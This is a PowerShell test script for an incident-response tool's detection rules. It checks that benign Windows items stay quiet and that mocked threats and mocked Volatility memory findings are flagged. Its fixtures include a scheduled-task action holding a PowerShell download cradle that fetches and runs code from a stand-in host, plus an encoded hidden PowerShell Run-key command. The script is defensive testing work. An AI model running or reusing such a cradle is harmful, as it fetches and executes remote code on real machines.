<#
.SYNOPSIS
    Offline checks for the detection rules, using hand-made evidence. No admin rights,
    network or real scan needed.

.EXAMPLE
    pwsh -NoProfile -File .\Scripts\Tests\Test-IRDetections.ps1
#>
Set-StrictMode -Version Latest
$ErrorActionPreference = 'Stop'

. "$PSScriptRoot\..\Lib\IR.Logging.ps1"
. "$PSScriptRoot\..\Lib\IR.Detections.ps1"
. "$PSScriptRoot\..\Lib\IR.MemoryForensics.ps1"

$config = Get-Content -LiteralPath "$PSScriptRoot\..\..\config.json" -Raw | ConvertFrom-Json
$logger = New-IRLogger -LogPath (Join-Path ([IO.Path]::GetTempPath()) 'eira-detection-tests.log')

$script:failures = 0
function Assert-IR([bool]$Condition, [string]$Name) {
    if ($Condition) { Write-Host "  PASS  $Name" -ForegroundColor Green }
    else { Write-Host "  FAIL  $Name" -ForegroundColor Red; $script:failures++ }
}

function New-Collection([hashtable]$Parts) {
    $base = [ordered]@{
        HostName = 'TESTHOST'; Processes = @(); NetworkConnections = @(); SecurityEvents = @()
        Autoruns = @(); RegistryRunKeys = @(); Services = @(); ScheduledTasks = @()
        KernelDrivers = @(); KernelSecurity = $null; KernelEvents = @()
    }
    foreach ($k in $Parts.Keys) { $base[$k] = $Parts[$k] }
    return [pscustomobject]$base
}

function Find-IR([pscustomobject]$Collection) {
    return @(Get-IRDetections -Collection $Collection -Config $config -Logger $logger)
}

Write-Host "`nFalse positives from the first real scan stay quiet"
$clean = @(Find-IR (New-Collection @{
    Processes = @(
        [pscustomobject]@{ Name = 'WidgetService.exe'; ProcessId = 10; ParentProcessId = 1; CommandLine = ''; ExecutablePath = 'C:\Program Files\WindowsApps\MicrosoftWindows.Client.WebExperience_1\Dashboard\WidgetService.exe'; IsSigned = $true; IsMicrosoftSigned = $false; SignatureStatus = 'PackageSigned'; Signer = 'Windows app package' }
    )
    RegistryRunKeys = @(
        [pscustomobject]@{ Hive = 'HKCU:\Software\Microsoft\Windows\CurrentVersion\Run'; Name = 'Teams'; Command = '"C:\Users\me\AppData\Local\Microsoft\Teams\Update.exe" --processStart Teams.exe'; ImagePath = 'C:\Users\me\AppData\Local\Microsoft\Teams\Update.exe'; SignatureStatus = 'Valid'; Signer = 'Microsoft Corporation'; IsTrusted = $true }
        [pscustomobject]@{ Hive = 'HKCU:\Software\Microsoft\Windows\CurrentVersion\Run'; Name = 'Figma Agent'; Command = '"C:\Users\me\AppData\Local\FigmaAgent\figma_agent.exe"'; ImagePath = 'C:\Users\me\AppData\Local\FigmaAgent\figma_agent.exe'; SignatureStatus = 'Valid'; Signer = 'Figma, Inc.'; IsTrusted = $true }
    )
    Services = @(
        [pscustomobject]@{ Name = 'WinDefend'; DisplayName = 'Microsoft Defender Antivirus Service'; State = 'Running'; StartMode = 'Auto'; PathName = '"C:\ProgramData\Microsoft\Windows Defender\Platform\4.18.1\MsMpEng.exe"'; ImagePath = 'C:\ProgramData\Microsoft\Windows Defender\Platform\4.18.1\MsMpEng.exe'; SignatureStatus = 'Valid'; Signer = 'Microsoft Windows Publisher'; IsTrusted = $true }
    )
    ScheduledTasks = @(
        [pscustomobject]@{ TaskName = 'Opera scheduled Autoupdate'; TaskPath = '\'; State = 'Ready'; Actions = 'C:\Users\me\AppData\Local\Programs\Opera\launcher.exe --scheduledautoupdate'; ImagePath = 'C:\Users\me\AppData\Local\Programs\Opera\launcher.exe'; SignatureStatus = 'Valid'; Signer = 'Opera Norway AS'; IsTrusted = $true; LastRunTime = $null; NextRunTime = $null }
        [pscustomobject]@{ TaskName = 'UninstallSMB1ClientTask'; TaskPath = '\Microsoft\Windows\SMB\'; State = 'Disabled'; Actions = '%windir%\system32\WindowsPowerShell\v1.0\powershell.exe -ExecutionPolicy Unrestricted -NonInteractive -NoProfile -WindowStyle Hidden "& %windir%\system32\WindowsPowerShell\v1.0\Modules\SmbShare\DisableUnusedSmb1.ps1 -Scenario Client"'; ImagePath = 'C:\Windows\system32\WindowsPowerShell\v1.0\powershell.exe'; SignatureStatus = 'Valid'; Signer = 'Microsoft Windows'; IsTrusted = $true; LastRunTime = $null; NextRunTime = $null }
        [pscustomobject]@{ TaskName = 'COM task'; TaskPath = '\Microsoft\'; State = 'Ready'; Actions = 'COM handler {1234}'; ImagePath = $null; SignatureStatus = 'NoPath'; Signer = $null; IsTrusted = $false; LastRunTime = $null; NextRunTime = $null }
    )
    NetworkConnections = @(
        [pscustomobject]@{ LocalAddress = '127.0.0.1'; LocalPort = 50000; RemoteAddress = '127.0.0.1'; RemotePort = 8080; State = 'Established'; OwningProcess = 10 }
    )
    KernelDrivers = @(
        [pscustomobject]@{ Name = 'ACPI'; DisplayName = 'ACPI'; ImagePath = 'C:\Windows\System32\drivers\ACPI.sys'; FileExists = $true; SignatureStatus = 'Valid'; Signer = 'Microsoft Windows'; IsMicrosoftSigned = $true; IsTrusted = $true; Sha256 = 'AA' }
        [pscustomobject]@{ Name = 'WdBoot'; DisplayName = 'Defender boot'; ImagePath = 'C:\ProgramData\Microsoft\Windows Defender\Platform\4.18.1\Drivers\WdBoot.sys'; FileExists = $true; SignatureStatus = 'Valid'; Signer = 'Microsoft Windows'; IsMicrosoftSigned = $true; IsTrusted = $true; Sha256 = 'BB' }
    )
    KernelSecurity = [pscustomobject]@{ SystemStartOptions = 'NOEXECUTE=OPTIN FVEBOOT=2654208'; TestSigning = $false; IntegrityChecksDisabled = $false; KernelDebug = $false; SecureBootEnabled = $true; MemoryIntegrityRunning = $true; VulnerableDriverBlocklist = $null; LsaProtection = $true }
}))
Assert-IR ($clean.Count -eq 0) "no findings for packaged apps, signed per-user apps, Defender, built-in SMB1 script task, COM tasks, loopback, standard drivers (got $($clean.Count): $(($clean | ForEach-Object Title) -join ' | '))"

Write-Host "`nReal threats are still caught"
$bad = @(Find-IR (New-Collection @{
    Processes = @(
        [pscustomobject]@{ Name = 'svch0st.exe'; ProcessId = 20; ParentProcessId = 1; CommandLine = ''; ExecutablePath = 'C:\Users\me\AppData\Roaming\svch0st.exe'; IsSigned = $false; IsMicrosoftSigned = $false; SignatureStatus = 'NotSigned'; Signer = $null }
        [pscustomobject]@{ Name = 'tool.exe'; ProcessId = 21; ParentProcessId = 1; CommandLine = ''; ExecutablePath = 'C:\Program Files\Tool\tool.exe'; IsSigned = $false; IsMicrosoftSigned = $false; SignatureStatus = 'HashMismatch'; Signer = 'Contoso' }
        [pscustomobject]@{ Name = 'svch0st.exe'; ProcessId = 22; ParentProcessId = 1; CommandLine = ''; ExecutablePath = 'C:\Users\me\AppData\Roaming\svch0st.exe'; IsSigned = $false; IsMicrosoftSigned = $false; SignatureStatus = 'NotSigned'; Signer = $null }
    )
    RegistryRunKeys = @(
        [pscustomobject]@{ Hive = 'HKCU:\...\Run'; Name = 'Updater'; Command = 'powershell.exe -w hidden -enc SQBFAFgA'; ImagePath = 'C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe'; SignatureStatus = 'Valid'; Signer = 'Microsoft Windows'; IsTrusted = $true }
        [pscustomobject]@{ Hive = 'HKCU:\...\Run'; Name = 'Helper'; Command = 'C:\Users\me\AppData\Roaming\svch0st.exe'; ImagePath = 'C:\Users\me\AppData\Roaming\svch0st.exe'; SignatureStatus = 'NotSigned'; Signer = $null; IsTrusted = $false }
    )
    ScheduledTasks = @(
        [pscustomobject]@{ TaskName = 'Cradle'; TaskPath = '\'; State = 'Ready'; Actions = 'C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe -nop -c "IEX (New-Object Net.WebClient).DownloadString(''https://203.0.113.9/a'')"'; ImagePath = 'C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe'; SignatureStatus = 'Valid'; Signer = 'Microsoft Windows'; IsTrusted = $true; LastRunTime = $null; NextRunTime = $null }
        [pscustomobject]@{ TaskName = 'Sync'; TaskPath = '\'; State = 'Ready'; Actions = 'wscript.exe C:\Users\Public\sync.vbs'; ImagePath = 'C:\Windows\System32\wscript.exe'; SignatureStatus = 'Valid'; Signer = 'Microsoft Windows'; IsTrusted = $true; LastRunTime = $null; NextRunTime = $null }
    )
    NetworkConnections = @(
        [pscustomobject]@{ LocalAddress = '10.0.0.5'; LocalPort = 50001; RemoteAddress = '203.0.113.9'; RemotePort = 4444; State = 'Established'; OwningProcess = 20 }
        [pscustomobject]@{ LocalAddress = '10.0.0.5'; LocalPort = 50002; RemoteAddress = '203.0.113.9'; RemotePort = 4444; State = 'Established'; OwningProcess = 20 }
        [pscustomobject]@{ LocalAddress = '10.0.0.5'; LocalPort = 50003; RemoteAddress = '10.0.0.9'; RemotePort = 5985; State = 'Established'; OwningProcess = 21 }
    )
    SecurityEvents = @(
        [pscustomobject]@{ TimeCreated = (Get-Date); Id = 4732; LevelDisplayName = 'Information'; ProviderName = 'x'; LogName = 'Security'; Message = ''; SubjectUserSid = 'S-1-5-21-1'; SubjectUserName = 'eve'; SubjectDomainName = 'CORP'; MemberName = 'CN=eve'; MemberSid = 'S-1-5-21-1'; TargetGroup = 'Administrators' }
        [pscustomobject]@{ TimeCreated = (Get-Date); Id = 4672; LevelDisplayName = 'Information'; ProviderName = 'x'; LogName = 'Security'; Message = ''; SubjectUserSid = 'S-1-5-18'; SubjectUserName = 'SYSTEM'; SubjectDomainName = 'NT AUTHORITY'; MemberName = $null; MemberSid = $null; TargetGroup = $null }
        [pscustomobject]@{ TimeCreated = (Get-Date); Id = 4672; LevelDisplayName = 'Information'; ProviderName = 'x'; LogName = 'Security'; Message = ''; SubjectUserSid = 'S-1-5-21-2'; SubjectUserName = 'admin'; SubjectDomainName = 'CORP'; MemberName = $null; MemberSid = $null; TargetGroup = $null }
        [pscustomobject]@{ TimeCreated = (Get-Date).AddMinutes(5); Id = 4672; LevelDisplayName = 'Information'; ProviderName = 'x'; LogName = 'Security'; Message = ''; SubjectUserSid = 'S-1-5-21-2'; SubjectUserName = 'admin'; SubjectDomainName = 'CORP'; MemberName = $null; MemberSid = $null; TargetGroup = $null }
    )
    KernelDrivers = @(
        [pscustomobject]@{ Name = 'RTCore64'; DisplayName = 'RTCore64'; ImagePath = 'C:\Windows\System32\drivers\RTCore64.sys'; FileExists = $true; SignatureStatus = 'Valid'; Signer = 'Micro-Star'; IsMicrosoftSigned = $false; IsTrusted = $true; Sha256 = 'CC' }
        [pscustomobject]@{ Name = 'evil'; DisplayName = 'evil'; ImagePath = 'C:\Users\me\AppData\Local\Temp\evil.sys'; FileExists = $true; SignatureStatus = 'NotSigned'; Signer = $null; IsMicrosoftSigned = $false; IsTrusted = $false; Sha256 = 'DD' }
        [pscustomobject]@{ Name = 'ghost'; DisplayName = 'ghost'; ImagePath = 'C:\Windows\System32\drivers\ghost.sys'; FileExists = $false; SignatureStatus = 'NotFound'; Signer = $null; IsMicrosoftSigned = $false; IsTrusted = $false; Sha256 = $null }
    )
    KernelSecurity = [pscustomobject]@{ SystemStartOptions = 'TESTSIGNING DEBUG'; TestSigning = $true; IntegrityChecksDisabled = $false; KernelDebug = $true; SecureBootEnabled = $false; MemoryIntegrityRunning = $false; VulnerableDriverBlocklist = $false; LsaProtection = $false }
    KernelEvents = @(
        [pscustomobject]@{ Source = 'DriverInstall'; TimeCreated = (Get-Date); Id = 7045; Name = 'evil'; ImagePath = 'C:\Users\me\AppData\Local\Temp\evil.sys'; Detail = 'kernel mode driver' }
        [pscustomobject]@{ Source = 'CodeIntegrity'; TimeCreated = (Get-Date); Id = 3033; Name = 'evil.sys'; ImagePath = '\Device\HarddiskVolume3\Temp\evil.sys'; Detail = 'Code Integrity determined that a process attempted to load evil.sys that did not meet signing requirements.' }
    )
}))

function Has([string]$Pattern, [string]$Severity, [string]$Technique) {
    $m = @($bad | Where-Object { $_.Title -match $Pattern })
    if ($m.Count -eq 0) { return $false }
    if ($Severity -and ($m | Where-Object { $_.Severity -eq $Severity }).Count -eq 0) { return $false }
    if ($Technique -and ($m | Where-Object { $_.TechniqueId -eq $Technique }).Count -eq 0) { return $false }
    return $true
}

Assert-IR (Has 'Unsigned program running: svch0st' 'Medium' '') 'unsigned binary in AppData -> Medium, no fake technique'
Assert-IR (@($bad | Where-Object { $_.Title -match 'svch0st' -and $_.Category -eq 'BinarySigning' }).Count -eq 1) 'two processes from one file -> one finding'
Assert-IR (Has 'Invalid code signature: tool.exe' 'High' 'T1036.001') 'tampered signature -> High T1036.001'
Assert-IR (Has 'Run key: Updater' 'High' 'T1547.001') 'encoded PowerShell in Run key -> High T1547.001'
Assert-IR (Has 'Run key: Helper' 'High' 'T1547.001') 'unsigned AppData Run key -> High'
Assert-IR (Has 'scheduled task: \\Cradle' 'Medium' 'T1053.005') 'PowerShell download cradle from System32 -> still caught'
Assert-IR (Has 'scheduled task: \\Sync' 'Medium' 'T1053.005') 'wscript + .vbs scheduled task -> Medium T1053.005'
Assert-IR (@($bad | Where-Object { $_.Title -match '203\.0\.113\.9:4444' }).Count -eq 1) 'duplicate C2 connections -> one finding'
Assert-IR (Has '203\.0\.113\.9:4444 from svch0st' 'High' 'T1071') 'port 4444 -> High T1071 with process name'
Assert-IR (Has '10\.0\.0\.9:5985' 'Medium' 'T1021.006') 'WinRM port -> T1021.006 Lateral Movement'
Assert-IR (Has 'Account added to Administrators' 'High' 'T1098') '4732 to Administrators -> High T1098'
Assert-IR (@($bad | Where-Object { $_.Title -match 'Privileged logons' }).Count -eq 1) '4672: SYSTEM ignored, admin grouped into one finding'
Assert-IR (Has 'Privileged logons by CORP\\admin' 'Low' 'T1078') '4672 -> Low T1078'
Assert-IR (Has 'Known vulnerable driver loaded: RTCore64.sys' 'High' 'T1068') 'BYOVD driver name -> High T1068'
Assert-IR (Has 'Unsigned kernel driver loaded: evil.sys' 'High' 'T1014') 'unsigned driver -> High T1014'
Assert-IR (Has 'unusual folder: evil.sys' 'High' 'T1543.003') 'driver from Temp -> High'
Assert-IR (Has "Loaded driver's file is missing: ghost.sys" 'Medium' 'T1014') 'loaded driver without file -> Medium'
Assert-IR (Has 'signature enforcement weakened' 'High' 'T1553.006') 'test signing -> High T1553.006'
Assert-IR (Has 'Kernel debugging is enabled' 'Medium' '') 'kernel debug -> Medium'
Assert-IR (Has 'Secure Boot is off' 'Medium' 'T1542') 'Secure Boot off -> Medium T1542'
Assert-IR (Has 'vulnerable driver blocklist' 'Medium' '') 'blocklist disabled -> Medium'
Assert-IR (Has 'Memory integrity' 'Low' '') 'HVCI off -> Low'
Assert-IR (Has 'LSA protection' 'Low' 'T1003.001') 'LSA protection off -> Low'
Assert-IR (Has 'New kernel driver installed: evil' 'High' 'T1543.003') 'driver installed from Temp -> High'
Assert-IR (Has 'rejected or flagged a driver: evil.sys' 'Medium' 'T1014') 'Code Integrity driver event -> Medium'
$dangling = @(Find-IR (New-Collection @{
    RegistryRunKeys = @([pscustomobject]@{ Hive = 'HKCU:\...\Run'; Name = 'Teams'; Command = 'C:\Users\me\AppData\Local\Microsoft\Teams\Update.exe --processStart Teams.exe'; ImagePath = 'C:\Users\me\AppData\Local\Microsoft\Teams\Update.exe'; SignatureStatus = 'NotFound'; Signer = $null; IsTrusted = $false })
}))
Assert-IR ($dangling.Count -eq 1 -and $dangling[0].Severity -eq 'Low') 'Run key to a missing file in AppData -> Low (hijackable), not High'
$dupes = @(Find-IR (New-Collection @{
    RegistryRunKeys = @([pscustomobject]@{ Hive = 'HKCU:\...\Run'; Name = 'Teams'; Command = 'C:\Users\me\AppData\Local\Old\Teams.exe'; ImagePath = 'C:\Users\me\AppData\Local\Old\Teams.exe'; SignatureStatus = 'NotFound'; Signer = $null; IsTrusted = $false })
    Autoruns = @(
        [pscustomobject]@{ 'Entry' = 'Teams'; 'Entry Location' = 'HKCU\...\Run'; 'Signer' = ''; 'Image Path' = 'File not found: C:\Users\me\AppData\Local\Old\Teams.exe'; 'Launch String' = 'Teams.exe' }
        [pscustomobject]@{ 'Entry' = 'Teams'; 'Entry Location' = 'HKCU\...\RunOnce'; 'Signer' = ''; 'Image Path' = 'File not found: C:\Users\me\AppData\Local\Old\Teams.exe'; 'Launch String' = 'Teams.exe' }
    )
}))
$twoTasks = @(Find-IR (New-Collection @{
    ScheduledTasks = @(
        [pscustomobject]@{ TaskName = 'Updater A'; TaskPath = '\'; State = 'Ready'; Actions = 'C:\Users\me\AppData\Local\Gone\up.exe'; ImagePath = 'C:\Users\me\AppData\Local\Gone\up.exe'; SignatureStatus = 'NotFound'; Signer = $null; IsTrusted = $false; LastRunTime = $null; NextRunTime = $null }
        [pscustomobject]@{ TaskName = 'Updater B'; TaskPath = '\'; State = 'Ready'; Actions = 'C:\Users\me\AppData\Local\Gone\up.exe'; ImagePath = 'C:\Users\me\AppData\Local\Gone\up.exe'; SignatureStatus = 'NotFound'; Signer = $null; IsTrusted = $false; LastRunTime = $null; NextRunTime = $null }
    )
}))
Assert-IR ($twoTasks.Count -eq 2) 'two different tasks with the same missing target -> two findings'
Assert-IR ($dupes.Count -eq 1 -and $dupes[0].Title -match 'Run key') 'same target from Run key + 2 Autoruns rows -> one finding (built-in kept)'
Assert-IR (@($bad | Where-Object { $_.TechniqueId -in 'T1060', 'T1055' }).Count -eq 0) 'retired/incorrect IDs T1060 and T1055 are gone'

Write-Host ''
Write-Host 'Memory forensics (Volatility 3 output)'
# Shaped like `vol -r json` output: tree plugins nest child rows under __children.
$vol = @{
    'windows.info'      = '[{"Variable":"Kernel Base","Value":"0xf80000000000","__children":[]}]'
    'windows.pslist'    = '[{"PID":4,"PPID":0,"ImageFileName":"System","ExitTime":null,"__children":[{"PID":700,"PPID":4,"ImageFileName":"smss.exe","ExitTime":null,"__children":[]}]},{"PID":5000,"PPID":700,"ImageFileName":"chrome.exe","ExitTime":null,"__children":[]},{"PID":6000,"PPID":700,"ImageFileName":"notepad.exe","ExitTime":null,"__children":[]}]'
    'windows.psscan'    = '[{"PID":4,"ImageFileName":"System","ExitTime":null,"Offset(V)":1,"__children":[]},{"PID":700,"ImageFileName":"smss.exe","ExitTime":null,"__children":[]},{"PID":5000,"ImageFileName":"chrome.exe","ExitTime":null,"__children":[]},{"PID":6000,"ImageFileName":"notepad.exe","ExitTime":null,"__children":[]},{"PID":6666,"PPID":700,"ImageFileName":"evil.exe","ExitTime":null,"CreateTime":"2026-12-13T10:00:00","Offset(V)":2,"__children":[]},{"PID":7777,"ImageFileName":"old.exe","ExitTime":"2026-12-13T09:00:00","__children":[]}]'
    'windows.modules'   = '[{"Name":"ntoskrnl.exe","Path":"\\SystemRoot\\system32\\ntoskrnl.exe","__children":[]},{"Name":"tcpip.sys","__children":[]}]'
    'windows.modscan'   = '[{"Name":"ntoskrnl.exe","__children":[]},{"Name":"tcpip.sys","__children":[]},{"Name":"rk.sys","Path":"\\??\\C:\\Users\\me\\rk.sys","__children":[]},{"Name":"rk.sys","__children":[]}]'
    'windows.ssdt'      = '[{"Index":0,"Address":1,"Module":"ntoskrnl","Symbol":"NtAccessCheck","__children":[]},{"Index":1,"Address":2,"Module":"win32k","Symbol":"NtUserX","__children":[]},{"Index":2,"Address":3,"Module":"rk","Symbol":"NtOpenProcess","__children":[]}]'
    'windows.callbacks' = '[{"Type":"PspCreateProcessNotifyRoutine","Callback":1,"Module":"WdFilter","Detail":null,"__children":[]},{"Type":"PspLoadImageNotifyRoutine","Callback":2,"Module":"UNKNOWN","Detail":null,"__children":[]}]'
    'windows.malfind'   = '[{"PID":5000,"Process":"chrome.exe","Protection":"PAGE_EXECUTE_READWRITE","Hexdump":"48 8b 05 00","__children":[]},{"PID":6000,"Process":"notepad.exe","Protection":"PAGE_EXECUTE_READWRITE","Hexdump":"4d 5a 90 00 03","Start VPN":4096,"__children":[]},{"PID":6000,"Process":"notepad.exe","Protection":"PAGE_EXECUTE_READWRITE","Hexdump":"00 00","__children":[]},{"PID":7000,"Process":"svchost.exe","Protection":"PAGE_EXECUTE_READWRITE","Hexdump":"fc 48 83","__children":[]}]'
}
$results = [ordered]@{}
foreach ($k in $vol.Keys) { $results[$k] = @(ConvertTo-IRFlatRows ($vol[$k] | ConvertFrom-Json -Depth 100)) }
Assert-IR ($results['windows.pslist'].Count -eq 4) 'nested Volatility rows are flattened (pslist: 4 rows incl. child)'
$analysis = [pscustomobject]@{ Results = $results; Errors = @{}; JitProcesses = (Get-IRDeepScanSettings $config).JitProcesses }
$mem = @(Get-IRMemoryDetections -Analysis $analysis -HostName 'TEST')
function HasMem([string]$Pattern, [string]$Severity) { @($mem | Where-Object { $_.Title -match $Pattern -and $_.Severity -eq $Severity }).Count -eq 1 }
Assert-IR (HasMem 'Hidden process: evil\.exe' 'High') 'process in psscan but not pslist -> High hidden process'
Assert-IR (-not (HasMem 'old\.exe' 'High')) 'exited process left in memory -> ignored'
Assert-IR (HasMem 'not in the loaded list: rk\.sys' 'Medium') 'unlinked kernel module -> Medium, reported once'
Assert-IR (HasMem 'System call hooked: NtOpenProcess -> rk' 'Critical') 'SSDT entry outside the kernel -> Critical'
Assert-IR (@($mem | Where-Object Title -match 'NtUserX|NtAccessCheck').Count -eq 0) 'SSDT entries in ntoskrnl/win32k -> ignored'
Assert-IR (HasMem 'callback in unbacked memory \(PspLoadImageNotifyRoutine\)' 'High') 'kernel callback in unknown module -> High'
Assert-IR (HasMem 'injection in notepad\.exe' 'High') 'malfind with MZ header -> High, one finding per process'
Assert-IR (HasMem 'injection in svchost\.exe' 'Medium') 'malfind shellcode in non-JIT process -> Medium'
Assert-IR (@($mem | Where-Object Title -match 'chrome').Count -eq 0) 'JIT code in a browser -> ignored'
Assert-IR ($mem.Count -eq 6) "exactly the expected memory findings (got $($mem.Count))"
$ready = Get-IRDeepScanReadiness -Config $config
Assert-IR ($null -ne $ready.Ready -and $ready.Problems -is [array]) "readiness check returns a verdict (Ready=$($ready.Ready); $($ready.Problems.Count) problem(s))"
$synced = Get-IRDeepScanReadiness -Config ([pscustomobject]@{ DeepScan = [pscustomobject]@{ ImageDirectory = (Join-Path $env:USERPROFILE 'OneDrive\mem') } })
Assert-IR (@($synced.Problems | Where-Object { $_ -match 'OneDrive' }).Count -eq 1) 'image folder inside OneDrive -> refused'

Write-Host ''
if ($script:failures) { Write-Host "$script:failures check(s) failed" -ForegroundColor Red; exit 1 }
Write-Host 'All detection checks passed' -ForegroundColor Green
